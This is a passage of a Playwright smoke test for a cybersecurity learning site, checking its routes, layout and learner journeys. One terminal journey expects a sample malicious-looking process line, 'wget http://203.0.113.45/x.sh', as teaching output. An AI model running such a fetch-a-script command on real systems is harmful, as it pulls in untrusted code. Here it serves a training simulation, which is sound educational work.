// Browser smoke test (runs in CI after the build, before deploy): serves site/, opens the key routes on a desktop
// (dark theme) and a phone (light theme), and plays three journeys a learner takes: an evidence lab to the end,
// a shadowed Agency shift to "Your turn", and a route started from a home role card with its route bar.
// It fails on page errors, failed requests to the site and sideways scrolling. Deliberately small and quick: the
// fuller checks (axe, screenshots) stay in tests/browser_check.mjs, run by hand. Writes nothing into site/.
//
//   python3 build.py --offline && node tests/smoke.mjs
import { createServer } from "node:http";
import { readdirSync, readFileSync, existsSync } from "node:fs";
import { execSync } from "node:child_process";
import { createRequire } from "node:module";
import { extname, join, normalize } from "node:path";

const require = createRequire(import.meta.url);
const ROOT = new URL("../site/", import.meta.url).pathname;
const TYPES = { ".webmanifest": "application/manifest+json", ".html": "text/html", ".js": "text/javascript", ".json": "application/json", ".png": "image/png", ".xml": "application/xml", ".css": "text/css", ".svg": "image/svg+xml", ".webp": "image/webp" };
const { chromium } = (() => { try { return require("playwright"); } catch { return require(execSync("npm root -g").toString().trim() + "/playwright"); } })();
const server = createServer((req, res) => {
  const p = normalize(decodeURIComponent(req.url.split("?")[0])).replace(/^(\.\.[/\\])+/, "");
  const file = join(ROOT, p.endsWith("/") ? p + "index.html" : p);
  if (!file.startsWith(ROOT) || !existsSync(file)) { res.writeHead(404); return res.end(); }
  res.writeHead(200, { "content-type": TYPES[extname(file)] || "application/octet-stream" }); res.end(readFileSync(file));
}).listen(0);
const base = `http://localhost:${server.address().port}/`;
const exe = ["/opt/pw-browsers/chromium/chrome-linux/chrome", "/opt/pw-browsers/chromium-1194/chrome-linux/chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome", "/Applications/Chromium.app/Contents/MacOS/Chromium"].find(existsSync);
const browser = await chromium.launch(exe ? { executablePath: exe } : {});
const labs = JSON.parse(readFileSync(new URL("../content/labs.json", import.meta.url), "utf8"));
const problems = [];
// Tool paths open one stop at a time and a first shift waits for the Linux path (25 Nov). Pages behind those gates are
// checked as a learner who has finished the tool paths; "tool paths and shifts start shut" checks the gates themselves.
const PATHS = (j => Array.isArray(j) ? j : j.paths)(JSON.parse(readFileSync(new URL("../content/paths.json", import.meta.url), "utf8")));
const PROGRESSED = (() => {
  const day = "2026-11-01", tool = PATHS.filter(p => p.tool);
  return { xp: 0, done: {}, missions: {}, agency: {},
    paths: Object.fromEntries(tool.map(p => [p.id, day])),
    labs: Object.fromEntries(tool.flatMap(p => (p.steps || []).filter(s => s.type === "lab").map(s => [s.id, day]))) };
})();
const GATED = r => /^#(lab-(tool|win)-|agency-)/.test(r);
// A journey that throws (a selector that never appears, say) is recorded as a problem and the rest still run.
const journey = async (name, fn) => { try { await fn(); } catch (e) { problems.push(`${name}: ${e.message.split("\n")[0]}`); } };

async function open(route, width, theme, progress = GATED(route) ? PROGRESSED : null) {
  const page = await browser.newPage({ viewport: { width, height: 900 }, reducedMotion: "reduce" });
  page.setDefaultTimeout(15000);
  const where = `${route} @${width}`;
  page.on("pageerror", e => problems.push(`${where}: page error: ${e.message}`));
  page.on("response", r => { if (r.url().startsWith(base) && r.status() >= 400) problems.push(`${where}: ${r.status()} ${r.url().slice(base.length)}`); });
  page.on("requestfailed", r => { if (r.url().startsWith(base)) problems.push(`${where}: failed ${r.url().slice(base.length)}`); });
  await page.addInitScript(([t, pr]) => { try { localStorage.setItem("pn-theme", t); if (pr) localStorage.setItem("patch-notes-progress", JSON.stringify(pr)); } catch (e) {} }, [theme, progress]);
  await page.goto(base + route);
  await page.waitForTimeout(400);
  return page;
}
const overflow = async (page, where) => {
  const over = await page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
  if (over > 0) problems.push(`${where}: scrolls sideways by ${over}px`);
};

// 1. Key routes: every tab, a cert page, and one of each kind of activity.
const ROUTES = ["#today", "#learn", "#missions", "#agency", "#exams", "#progress", "#news", "#cves", "#cert-network-plus", "#cert-a-plus-core-1", "#path-a-plus-core-1", "#cert-a-plus-core-2", "#path-a-plus-core-2",
  "#feedback", "#path-soc", "#path-network-engineer", "#path-ot-security", "#path-linux", "#path-windows", "#path-python", "#lab-tool-head", "#lesson-phishing", "#lesson-networking", "#lesson-computer-anatomy", "#python", "#build", "#build-network-builder", "#build-system-builder", "#build-security-builder", "#lab-win-ps-pipeline", "#lab-win-compare", "#lab-slow-network", "#lab-vlans", "#lab-network-builder", "#mission-dhcp", "#agency-shift-01", "#subnet-calc", "#lab-port-corridor", "#lab-firewall-packet", "#lab-vishing-call"];
for (const route of ROUTES) for (const [width, theme] of [[1280, "dark"], [390, "light"]]) {
  const page = await open(route, width, theme);
  if (!(await page.evaluate(() => (document.querySelector("main")?.innerText || "").trim().length > 40))) problems.push(`${route} @${width}: the page is empty`);
  await overflow(page, `${route} @${width}`);
  await page.close();
}

// The Hopper request journey follows the office build, makes its extra prerequisites explicit,
// and orders the network steps before server/service details. Part 2 explains that it builds on part 1.
await journey("Hopper journey connects the foundations and orders the request path", async () => {
  const first = await open("#lab-finding-the-server", 390, "light");
  const primer = first.locator(".jr-foundations");
  if (!/same networking ideas, a different setting/i.test(await primer.innerText())) problems.push("Hopper part 1: doesn't connect the phone example to the office network the learner built");
  if (!/introduction, not the whole prerequisite/i.test(await primer.innerText())) problems.push("Hopper part 1: doesn't distinguish the Networking lesson from the full prerequisites");
  if (!(await primer.locator('a[href="#path-network-engineer"]').count())) problems.push("Hopper part 1: no link to the full Network Engineer learning sequence");
  const titles = [];
  for (let i = 0; i < 3; i++) {
    titles.push((await first.locator("#jr-title").innerText()).trim());
    if (i < 2) await first.locator('#jr-ch [data-go="1"]').click();
  }
  if (titles.join("|") !== "From a name to an address|Who has 192.168.1.1?|Hop by hop across the internet") problems.push(`Hopper part 1: unexpected opening sequence ${titles.join(" → ")}`);
  await overflow(first, "Hopper part 1 foundations @390");
  await first.close();
  const second = await open("#lab-one-request", 1280, "dark");
  const next = second.locator(".jr-foundations");
  if (!/builds on part 1/i.test(await next.innerText())) problems.push("Hopper part 2: prerequisite bridge is missing");
  if (!(await next.locator('a[href="#lab-finding-the-server"]').count())) problems.push("Hopper part 2: no link back to part 1");
  await overflow(second, "Hopper part 2 foundations @1280");
  await second.close();
});

// The redundant-switch teaching scenario: inspect the calculated roles, break a forwarding uplink,
// and confirm the alternate port becomes the root port in the live Network Builder.
await journey("STP loop prevention and recovery", async () => {
  const page = await open("#build-network-builder", 1280, "dark");
  await page.click('[data-mode="free"]');
  await page.selectOption("#nb-scenario", "redundant");
  await page.click("#nb-load");
  await page.waitForSelector(".nb-stp-summary");
  if (!/Root bridge: S1/.test(await page.locator(".nb-stp-summary").innerText())) problems.push("STP: root bridge S1 wasn't shown");
  if (!/S3 Gi0\/2 is an alternate port/.test(await page.locator(".nb-stp-summary").innerText())) problems.push("STP: alternate port wasn't explained");
  if (!(await page.locator(".nv-stp-tag").count())) problems.push("STP: the blocked physical link wasn't labelled in the diagram");
  await page.click('[data-stp-inspect="S3"]');
  if (!/alternate\s+blocking/.test(await page.locator("#nb-out").innerText())) problems.push("STP: switch CLI didn't show the alternate blocking port");
  await page.locator('.nv-dev[data-node="S1"]').click();
  await page.locator('[data-port="Gi0/2"][data-pk="shutdown"]').check();
  await page.click('[data-stp-inspect="S3"]');
  if (!/root\s+forwarding/.test(await page.locator("#nb-out").innerText())) problems.push("STP: alternate port wasn't promoted after the forwarding uplink failed");
  await page.close();
});

// Signature features: the thing that makes each of these pages worth visiting must still be there. A rewrite once
// dropped the VLAN lab's live colour-coded diagram and addressing table (10 Nov) and nothing noticed until the owner
// did (19 Nov); if one of these goes missing, the build fails instead.
const SIGNATURE = {
  "#lab-attack-path": ["#ap-n-fs", "[data-def=\"tasks\"]", "#ap-stages li"],
  "#lab-write-the-finding": [".fd-gauge", "#fd-steps [data-down]", "#fd-chat [data-reply]"],
  "#lab-peel-the-payload": ["#pl-onion circle", "[data-op=\"utf16\"]", "#pl-val"],
  "#lab-three-ways-to-root": ["#pe-suid", "#pe-cmd", "#pe-legend li"],
  "#lab-talk-to-the-api": ["#api-go", "#api-form select", ".api-fix"],
  "#lab-syn-flood": ["#sf-p2", "#sf-cells i", "[data-set=\"cookies\"]"],
  "#lab-man-in-the-middle": ["#mm-sw-att", "#mm-tables table", "[data-act=\"dai\"]"],
  "#lab-bits-on-the-wire": ["#bw-path", ".bw-switches .bw-sw", "#bw-read .bw-nib"],
  "#agency": [".ag-badge > img", ".ag-b-name", ".ag-b-stamps .ag-bstamp"],
  "#lab-vlans": ["#v-diagram svg", "#v-diagram [data-seg]", ".vl-table table", "#v-now", "#v-tasks li", "#v-panel .sw-panel", "#v-now [data-nowhint]"],
  "#lab-intervlan": ["#v-diagram svg", ".vl-table table", "#v-now", "#v-now [data-nowhint]"],
  "#lab-linux-terminal": ["#t-pr .pm-seg", "#t-cmd .ln-p", "#t-now", "#t-now [data-nowhint]", "#t-tasks li", "#t-in"],
  "#lab-tool-head": ["#t-now", "#t-tasks li", "#t-in"],
  "#lab-net-detective": ["#t-now", "#t-now [data-nowhint]", "#t-tasks li", "#nd-links .nd-link"],
  "#lab-recon-basics": ["#t-now", ".scope-note", "#t-tasks li"],
  "#lab-sqli-log": [".ln-anat .ln-p", ".simplification", ".safe-note[data-safe=\"attacklog\"]"],
  "#lab-permissions": ["#pm-anat .pm-big", "#pm-now [data-nowhint]", "#pm-matrix table", ".pm-bits", "#pm-tasks li"],
  "#lab-network-builder": ["main svg"],
  "#lab-finding-the-server": [".jr-foundations", ".jr-foundation-note", '.jr-foundation-links a[href="#path-network-engineer"]', '.jr-foundation-links a[href="#lesson-networking"]', '.jr-foundation-links a[href="#build-network-builder"]'],
  "#lab-one-request": [".jr-foundations", ".jr-foundation-note", '.jr-foundation-links a[href="#lab-finding-the-server"]'],
  "#lab-firewall-packet": ["#fwg-chip", ".fwg-rule"],
  "#lab-telnet-ssh": ["#tap-svg", "#tap-go"],
  "#lab-sqli-shop": [".bw #ws-u", "#sq-behind", "#sq-safe"],
  "#lab-malware-tree": [".pt-node", "#lab-pre"],
  "#lesson-networking": [".flow .flow-stage", ".flow-node"],
  "#lesson-zero-day": [".zd-svg", "#zd-n"],
  "#lesson-attack-models": [".kc-chain", "[data-run]"],
  "#lesson-ransomware": ["main .xpl"],
  "#lesson-computer-anatomy": [".pc-shot img", ".pc-pin", ".pc-detail", ".pc-part-list"],
  "#missions": [".pr-feature .lcard", ".pr-feature .pr-feature-go", ".pr-journeys a[href=\"#path-it-support\"]", ".pr-journeys a[href=\"#path-attack-defence\"]", ".pr-journeys a[href=\"#path-network-engineer\"]", ".pr-journeys a[href=\"#path-soc\"]", ".pr-journeys a[href=\"#path-ot-security\"]"],
  "#path-attack-defence": [".steps li", "text=Optional learning path", "#leads-h"],
  "#path-ot-security": [".steps li", "text=Optional learning path", "#leads-h"],
  "#exams": [".xdials .xdial svg"],
  "#learn": [".lmap .lmap-stop", ".lmap-head .btn", "#lessons-top", "#lgrid .lcard"],
  "#build": [".build-grid .build-card", ".build-card .btn.brand"],
  "#python": [".py-editor-panel", "#py-code", "#py-run", "#py-topic-list"],
  "#build-system-builder": [".sb-machine", "#sb-check-list", "#sb-test"],
  "#build-security-builder": [".secb-machine", "#secb-check-list", "#secb-test"],
  "#lab-win-ps-pipeline": ["#t-pr .pm-seg", "#t-now", "#t-tasks li", "#t-in"],
  "#lab-win-compare": ["#t-pr .pm-seg", "#t-now", "#t-tasks li", "#t-in"],
  "#today": [".home-hero .hh-screen", ".home-hero .hm-frame .hm-glass", ".home-build", '.home-build a[href="#build"]', '.home-build a[href="#build-network-builder"]'],
};
await journey("signature features", async () => {
  for (const [route, sels] of Object.entries(SIGNATURE)) {
    const page = await open(route, 1280, "dark");
    for (const sel of sels) {
      const found = await page.waitForSelector(sel, { state: "attached", timeout: 6000 }).then(() => true, () => false);
      if (!found) problems.push(`${route}: its signature feature "${sel}" is missing`);
    }
    await page.close();
  }
});

// 5 Dec audit: tool paths kept their order everywhere, so the A+ Core 2 route stopped at stop 2. Now a tool stop waits
// only for someone walking its own path; from another route, an exam page or a link it opens with a "recommended first"
// note. Every Agency shift is open from the start, with shift 1 marked as the place to start.
await journey("tool path stops keep their order on the path, and open with a note from elsewhere", async () => {
  const onTrail = async (trail, route) => {
    const page = await open("#path-" + trail, 1280, "dark", null);
    await page.evaluate(t => sessionStorage.setItem("pn-trail", t), trail);
    await page.goto(base + route); await page.waitForTimeout(600);
    return page;
  };
  let page = await onTrail("linux", "#lab-tool-head");
  if (!(await page.locator("main").innerText()).includes("stays shut until the one before it is done")) problems.push("#lab-tool-head: on the Linux path, a later stop should wait for the one before it");
  await page.close();
  for (const route of ["#lab-win-ip", "#lab-win-ps-users", "#lab-tool-grep"]) {
    page = await onTrail("a-plus-core-2", route);
    const text = await page.locator("main").innerText();
    if (text.includes("stays shut")) problems.push(`${route}: shut on the A+ Core 2 route`);
    if (!(await page.locator(".soft-gate a").count())) problems.push(`${route}: no "recommended first" note from the A+ Core 2 route`);
    if (!(await page.locator(".term-shell").count())) problems.push(`${route}: the terminal didn't open from the A+ Core 2 route`);
    await page.close();
  }
  page = await open("#lab-tool-py-count", 390, "light", null);
  if ((await page.locator("main").innerText()).includes("stays shut")) problems.push("#lab-tool-py-count: shut when opened from Practise");
  await page.close();
  page = await open("#agency-shift-02", 1280, "dark", null);
  if ((await page.locator("main").innerText()).includes("opens once")) problems.push("#agency-shift-02: shut for a new learner (every shift is open)");
  await page.close();
  page = await open("#agency", 1280, "dark", null);
  if (!/Start here/.test(await page.locator(".ag-rota").innerText())) problems.push("#agency: the rota doesn't say where to start");
  await page.close();
});

await journey("each tab's own name is an address", async () => {
  for (const [route, h1] of [["#practise", "Practise by doing"], ["#practice", "Practise by doing"], ["#home", "LEARN IT"]]) {
    const page = await open(route, 390, "light", null);
    if (!(await page.locator("main h1").first().innerText()).toUpperCase().includes(h1.toUpperCase())) problems.push(`${route}: didn't open its tab`);
    await page.close();
  }
});

await journey("a newcomer gets one start on Practise and named starts on Learn", async () => {
  const page = await open("#missions", 390, "dark", null);
  const heads = await page.locator("main h2").allInnerTexts();
  if (heads.filter(t => /start here/i.test(t)).length !== 1) problems.push(`#missions: expected one "Start here", got ${JSON.stringify(heads)}`);
  const journeys = await page.locator(".pr-journeys a").evaluateAll(as => as.map(a => a.getAttribute("href")));
  if (journeys[0] !== "#path-it-support") problems.push(`#missions: journeys should open with IT Support, got ${journeys}`);
  if (await page.locator(".pr-start[open]").count()) problems.push("#missions: the other tracks' picks should start folded");
  await page.close();
  const learn = await open("#learn", 390, "dark", null);
  if (!/^new to it\?/i.test((await learn.locator(".lmap-head .btn").innerText()).trim())) problems.push("#learn: a fresh learner's map button should say who it is for");
  if (!/New to security\?/.test(await learn.locator(".learn-start").innerText())) problems.push("#learn: the basics link should say who it is for");
  await learn.close();
});

await journey("on a phone Patch never stands over something to press or read", async () => {
  for (const route of ["#missions", "#learn", "#lab-vlans", "#lesson-phishing", "#progress"]) {
    const page = await open(route, 390, "dark", null);
    await page.waitForTimeout(900);
    for (const at of ["top", "end"]) {
      if (at === "end") { await page.evaluate(() => scrollTo(0, document.documentElement.scrollHeight)); await page.waitForTimeout(700); }
      const under = await page.evaluate(() => {
        const el = document.querySelector(".pn-companion"); if (!el || el.matches(".pn-peek, .pn-tucked")) return [];
        const pr = el.querySelector(".pn-co-figure").getBoundingClientRect(), out = new Set();
        const meets = r => r.right > pr.left + 4 && r.left < pr.right - 4 && r.bottom > pr.top + 4 && r.top < pr.bottom - 4;
        for (const fx of [0.1, 0.3, 0.5, 0.7, 0.9]) for (const fy of [0.1, 0.3, 0.5, 0.7, 0.9]) {
          const hit = document.elementsFromPoint(pr.left + pr.width * fx, pr.top + pr.height * fy).find(n => !el.contains(n)); if (!hit) continue;
          const press = hit.closest("a, button, input, select, textarea, summary, label");
          const text = [...hit.childNodes].some(n => { if (n.nodeType !== 3 || !n.textContent.trim()) return false; const g = document.createRange(); g.selectNodeContents(n); return [...g.getClientRects()].some(meets); });
          if (press || text) out.add((press || hit).textContent.trim().slice(0, 40));
        }
        return [...out];
      });
      if (under.length) problems.push(`${route} @390 ${at}: Patch stands over ${JSON.stringify(under)}`);
    }
    await page.close();
  }
  // Where he would cover a card he peeks from the edge, and the sliver still opens his menu.
  const page = await open("#missions", 390, "dark", null);
  await page.waitForTimeout(900);
  if (!(await page.locator(".pn-companion.pn-peek").count())) problems.push("#missions @390: Patch should peek beside the journey cards");
  else {
    const fig = await page.locator(".pn-co-figure").boundingBox();
    await page.mouse.click(fig.x + 8, fig.y + 30);
    if (!(await page.locator(".pn-companion.open .pn-co-acts button").count())) problems.push("#missions @390: tapping the peeking Patch should open his menu");
  }
  await page.close();
});

await journey("a new visitor can clock in to the first shift", async () => {
  const page = await open("#agency", 1280, "dark", null);
  if (!/Clock in/i.test(await page.locator(".ag-clockin").innerText())) problems.push("#agency: a new visitor can't clock in to shift 1");
  await page.close();
  const shift = await open("#agency-shift-01", 1280, "dark", null);
  if ((await shift.locator("main").innerText()).includes("opens once")) problems.push("#agency-shift-01: shut for a new visitor");
  await shift.close();
});

// New workshop regression journeys: persistence, path-aware back navigation and real Python execution.
await journey("System Builder restores saved controls and enforces read-only access", async () => {
  const page = await open("#build-system-builder", 1280, "dark");
  await page.locator('input[data-user="guest"]').uncheck();
  await page.locator('input[data-service="firewall"]').check();
  await page.locator('select[data-file="incident"][data-user="analyst"]').selectOption("read");
  await page.locator("#sb-test-user").selectOption("analyst");
  await page.locator("#sb-test-file").selectOption("incident");
  await page.locator("#sb-test-action").selectOption("write");
  await page.locator("#sb-test").click();
  if (!(await page.locator("#sb-access-result").innerText()).includes("cannot write")) problems.push("System Builder: read-only access allowed a write or gave no denial");
  await page.goto(base + "#build");
  await page.goto(base + "#build-system-builder");
  if (await page.locator('input[data-user="guest"]').isChecked()) problems.push("System Builder: Guest toggle did not restore saved disabled state");
  if (!(await page.locator('input[data-service="firewall"]').isChecked())) problems.push("System Builder: Firewall toggle did not restore saved enabled state");
  if (await page.locator('select[data-file="incident"][data-user="analyst"]').inputValue() !== "read") problems.push("System Builder: file permission did not restore saved read-only state");
  await page.close();
});
await journey("Security Builder restores saved controls and blocks RDP", async () => {
  const page = await open("#build-security-builder", 1280, "dark");
  await page.locator('input[data-control="firewall"]').check();
  await page.locator('select[data-rule="rdp"]').selectOption("block");
  await page.locator("#secb-test-service").selectOption("rdp");
  await page.locator("#secb-test").click();
  if (!(await page.locator("#secb-traffic-result").innerText()).includes("blocked")) problems.push("Security Builder: RDP was not blocked by the enabled firewall");
  await page.goto(base + "#build");
  await page.goto(base + "#build-security-builder");
  if (!(await page.locator('input[data-control="firewall"]').isChecked())) problems.push("Security Builder: firewall toggle did not restore saved state");
  if (await page.locator('select[data-rule="rdp"]').inputValue() !== "block") problems.push("Security Builder: RDP rule did not restore saved state");
  await page.close();
});
await journey("Linux terminal returns to its learning path", async () => {
  const page = await open("#path-linux", 1280, "dark");
  await page.locator('a[href="#lab-linux-terminal"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Linux")) problems.push("Linux terminal: back link does not name the Linux path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-linux");
  await page.close();
});
await journey("Linux terminal teaches commands before using them", async () => {
  const page = await open("#lab-tool-ps", 1280, "dark");
  const input = page.locator("#t-in"), output = page.locator("#t-out");
  await input.fill("help"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("Type help <command>"));
  await input.fill("help ps"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("A process is a program that is currently running"));
  const lesson = await output.innerText();
  if (!lesson.includes("PID") || !lesson.includes("controlling terminal") || !lesson.includes("ps aux | grep sshd")) problems.push("Linux terminal: help ps is missing option or output explanations");
  await input.fill("ps aux | grep wget"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("wget http://203.0.113.45/x.sh"));
  await input.fill("help pipe"); await input.press("Enter");
  await page.waitForFunction(() => document.querySelector("#t-out")?.textContent.includes("output from the command on its left"));
  await page.close();
});
await journey("Windows terminal returns to its learning path", async () => {
  const page = await open("#path-windows", 1280, "dark");
  await page.locator('a[href="#lab-win-where"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Windows")) problems.push("Windows terminal: back link does not name the Windows path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-windows");
  await page.close();
});
await journey("Python tool path returns from its first terminal stop", async () => {
  const page = await open("#path-python", 1280, "dark");
  await page.locator('a[href="#lab-tool-py-run"]').first().click();
  await page.waitForSelector("#t-in");
  const back = page.locator("#lab-root .view-head a.link-btn");
  if (!(await back.innerText()).includes("Python")) problems.push("Python terminal: back link does not name the Python path");
  await back.click();
  await page.waitForFunction(() => location.hash === "#path-python");
  await page.close();
});
await journey("Python workshop runs learner code, input and debugging", async () => {
  const page = await open("#python", 1280, "dark");
  const setCode = async code => page.evaluate(value => {
    // CodeMirror 5 keeps its instance on the wrapper it puts after the textarea, not on the textarea it hides.
    const textarea = document.querySelector("#py-code"), cm = textarea?.nextElementSibling?.CodeMirror;
    if (cm) cm.setValue(value);
    else { textarea.value = value; textarea.dispatchEvent(new Event("input", { bubbles: true })); }
  }, code);
  await page.waitForFunction(() => {
    const textarea = document.querySelector("#py-code");
    return textarea && (textarea.nextElementSibling?.CodeMirror || getComputedStyle(textarea).display !== "none");
  }, null, { timeout: 20000 });
  await setCode('print("Hello, world!")');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("Hello, world!"), null, { timeout: 60000 });
  page.on("dialog", dialog => dialog.accept("Ada"));
  await page.locator('[data-topic="input"]').click();
  await setCode('name = input("Name? ")\nprint("Hello", name)');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("Ada"), null, { timeout: 30000 });
  await page.locator('[data-topic="errors"]').click();
  await setCode('number = 10\ntext = "5"\nprint(number + text)');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("TypeError"), null, { timeout: 30000 });
  await setCode('number = 10\ntext = "5"\nprint(number + int(text))');
  await page.locator("#py-run").click();
  await page.waitForFunction(() => document.querySelector("#py-output")?.textContent.includes("15"), null, { timeout: 30000 });
  await page.locator("#py-check").click();
  if (!(await page.locator("#py-feedback").innerText()).includes("Step complete")) problems.push("Python debugging: corrected code did not complete the exercise");
  await page.close();
});

// Read a line: each labelled field is a real button that finds its value in the CLI.
await journey("Read a line links selected fields to the CLI", async () => {
  for (const width of [1280, 390]) {
    const page = await open("#lab-sqli-log", width, "dark");
    const parts = page.locator("#lab-anat [data-anat-part]");
    await parts.first().waitFor();
    if (await parts.count() < 2) problems.push("Read a line @" + width + ": expected several selectable fields");
    // A selection must clear an active filter, otherwise the corresponding source line can remain hidden.
    await page.locator("#lab-f").fill("no-such-log-value-should-match");
    await parts.nth(0).click();
    if (await page.locator("#lab-f").inputValue() !== "") problems.push("Read a line @" + width + ": selecting a field did not clear the log filter");
    if (await parts.nth(0).getAttribute("aria-pressed") !== "true") problems.push("Read a line @" + width + ": selected field is not announced as pressed");
    if (!(await page.locator("#lab-pre mark").count())) problems.push("Read a line @" + width + ": selected value was not highlighted in the CLI");
    await parts.nth(1).click();
    if (await parts.nth(0).getAttribute("aria-pressed") !== "false" || await parts.nth(1).getAttribute("aria-pressed") !== "true") problems.push("Read a line @" + width + ": changing fields did not move the selected state");
    await parts.nth(1).click();
    if (await parts.nth(1).getAttribute("aria-pressed") !== "false" || await page.locator("#lab-pre mark").count()) problems.push("Read a line @" + width + ": clicking the selected field again did not clear the highlight");
    await parts.nth(0).focus(); await page.keyboard.press("Enter");
    if (await parts.nth(0).getAttribute("aria-pressed") !== "true") problems.push("Read a line @" + width + ": keyboard activation did not select a field");
    await overflow(page, "Read a line @" + width);
    await page.close();
  }
});

// Keyboard accessibility: the first Tab reveals the skip link and Enter moves focus to main.
await journey("skip navigation", async () => {
  const page = await open("#today", 390, "dark");
  await page.keyboard.press("Tab");
  const first = await page.evaluate(() => ({ text: document.activeElement?.textContent?.trim(), href: document.activeElement?.getAttribute("href"), top: document.activeElement?.getBoundingClientRect().top }));
  if (first.href !== "#main" || !/skip to main content/i.test(first.text || "") || first.top < 0) problems.push("skip navigation: first Tab does not reveal the skip link");
  await page.keyboard.press("Enter");
  const target = await page.evaluate(() => ({ id: document.activeElement?.id, tag: document.activeElement?.tagName }));
  if (target.id !== "main") problems.push(`skip navigation: Enter did not focus main (focused ${target.id || target.tag})`);
  await page.close();
  // On any other page, skipping must keep you on that page (left to the browser, "#main" routed to the home page).
  const lesson = await open("#lesson-phishing", 1280, "light");
  await lesson.keyboard.press("Tab"); await lesson.keyboard.press("Enter"); await lesson.waitForTimeout(400);
  const after = await lesson.evaluate(() => ({ hash: location.hash, h1: document.querySelector("main h1")?.textContent, focus: document.activeElement?.id }));
  if (after.hash !== "#lesson-phishing" || !/phishing/i.test(after.h1 || "") || after.focus !== "main") problems.push(`skip navigation: on a lesson the skip link left the page (${JSON.stringify(after)})`);
  await lesson.close();
});

// Progress survives a full reload, including on the phone-sized layout.
await journey("progress persistence", async () => {
  const page = await browser.newPage({ viewport: { width: 390, height: 900 }, reducedMotion: "reduce" });
  page.setDefaultTimeout(15000);
  page.on("pageerror", e => problems.push(`progress persistence: page error: ${e.message}`));
  await page.addInitScript(() => {
    localStorage.setItem("pn-theme", "dark");
    localStorage.setItem("patch-notes-progress", JSON.stringify({ xp: 125, done: {}, labs: {}, missions: {}, agency: {} }));
  });
  await page.goto(base + "#progress");
  await page.waitForFunction(() => /uid=intern/i.test(document.querySelector("main h1")?.innerText || ""));
  const before = await page.locator("main h1").innerText();
  await page.reload();
  await page.waitForFunction(() => /uid=intern/i.test(document.querySelector("main h1")?.innerText || ""));
  const after = await page.locator("main h1").innerText();
  if (!/uid=intern/i.test(before)) problems.push(`progress persistence: expected intern rank after restore, saw "${before}"`);
  if (after !== before) problems.push(`progress persistence: rank changed after reload ("${before}" -> "${after}")`);
  await page.close();
});

// 2. An evidence lab, answered from its own content, to the end.
await journey("lab slow-network", async () => {
  const lab = labs.find(l => l.id === "slow-network"), page = await open("#lab-slow-network", 390, "light");
  await page.waitForSelector("#lab-steps");
  for (const [i, st] of lab.steps.entries()) {
    // Options are shown in a mixed order, so pick the right one by its text, not its authored position.
    if (st.type === "choice") await page.evaluate(([i, text]) => [...document.querySelectorAll(`.lab-step[data-i="${i}"] .opt`)].find(o => o.textContent.trim() === text).click(), [i, st.options[st.answer]]);
    else { await page.fill(`#ans-${i}`, st.answers[0]); await page.evaluate(i => document.querySelector(`[data-form="${i}"]`).requestSubmit(), i); }
  }
  const solved = await page.evaluate(() => document.querySelectorAll(".lab-step.got").length);
  if (solved !== lab.steps.length) problems.push(`lab slow-network: ${solved} of ${lab.steps.length} steps solved`);
  await page.close();
});

// 3. Shadow an Agency shift from clocking in to "Your turn", then start working it.
await journey("shadow shift-01", async () => {
  const page = await open("#agency-shift-01", 390, "light");
  await page.waitForSelector("#ag-tap");
  await page.evaluate(() => document.querySelector("#ag-tap").click());
  await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
  await page.waitForSelector("#ag-desk-go");
  await page.evaluate(() => { document.querySelector('[name="ag-level"][value="shadow"]').click(); document.querySelector("#ag-desk-go").click(); });
  await page.waitForSelector("#ag-sh-h");
  let steps = 1;
  while (await page.evaluate(() => { const b = document.querySelector("#ag-sh-next"); if (b) b.click(); return !!b; })) if (++steps > 120) break;
  if (!(await page.$('[data-turn="guided"]'))) problems.push(`shadow shift-01: never reached "Your turn" (${steps} steps)`);
  else {
    await page.evaluate(() => document.querySelector('[data-turn="guided"]').click());
    if (!(await page.evaluate(() => !document.querySelector("#ag-desk").hidden && document.querySelectorAll("#ag-queue li").length > 0))) problems.push("shadow shift-01: Your turn didn't open the desk");
  }
  await overflow(page, "shadow shift-01");
  await page.close();
});

// 3b. Work a shift by hand, guided: clock in, close every alert through the real close form (leaving part-way and
// carrying on once), then the handover
// form and the debrief. The engine is unit-tested; this checks the desk's form wiring actually drives it.
await journey("work shift-01", async () => {
  const page = await open("#agency-shift-01", 390, "light");
  await page.waitForSelector("#ag-tap");
  await page.evaluate(() => document.querySelector("#ag-tap").click());
  await page.waitForSelector("#ag-dossier:not([hidden])", { timeout: 20000 });
  await page.waitForSelector("#ag-desk-go");
  await page.evaluate(() => document.querySelector("#ag-desk-go").click());  // guided is the default
  await page.waitForSelector("#ag-desk:not([hidden])", { timeout: 10000 });
  for (let guard = 0; guard < 12; guard++) {
    const opened = await page.evaluate(() => { const b = document.querySelector("#ag-queue button.ag-qitem:not(.closed)"); if (b) { b.click(); return true; } return false; });
    if (opened && await page.$("#ag-closeform")) {
      await page.evaluate(() => document.querySelector("#ag-fill")?.click());   // "Show me the answer" fills the form
      await page.waitForTimeout(80);
      await page.evaluate(() => document.querySelector("#ag-closeform")?.requestSubmit());
      await page.waitForTimeout(120);
    }
    await page.evaluate(() => document.querySelector("#ag-wait")?.click());  // let late alerts arrive
    await page.waitForTimeout(80);
    if (guard === 1) {  // leave part-way, come back and carry on: the shift is saved on the device
      const closed = await page.$$eval("#ag-queue button.ag-qitem.closed", l => l.length), clock = await page.textContent("#ag-clock");
      await page.evaluate(() => { location.hash = "#agency"; });
      await page.waitForTimeout(300);
      await page.evaluate(() => { location.hash = "#agency-shift-01"; });
      await page.waitForSelector("#ag-carry", { timeout: 10000 }).catch(() => problems.push("work shift-01: no Carry on after leaving part-way"));
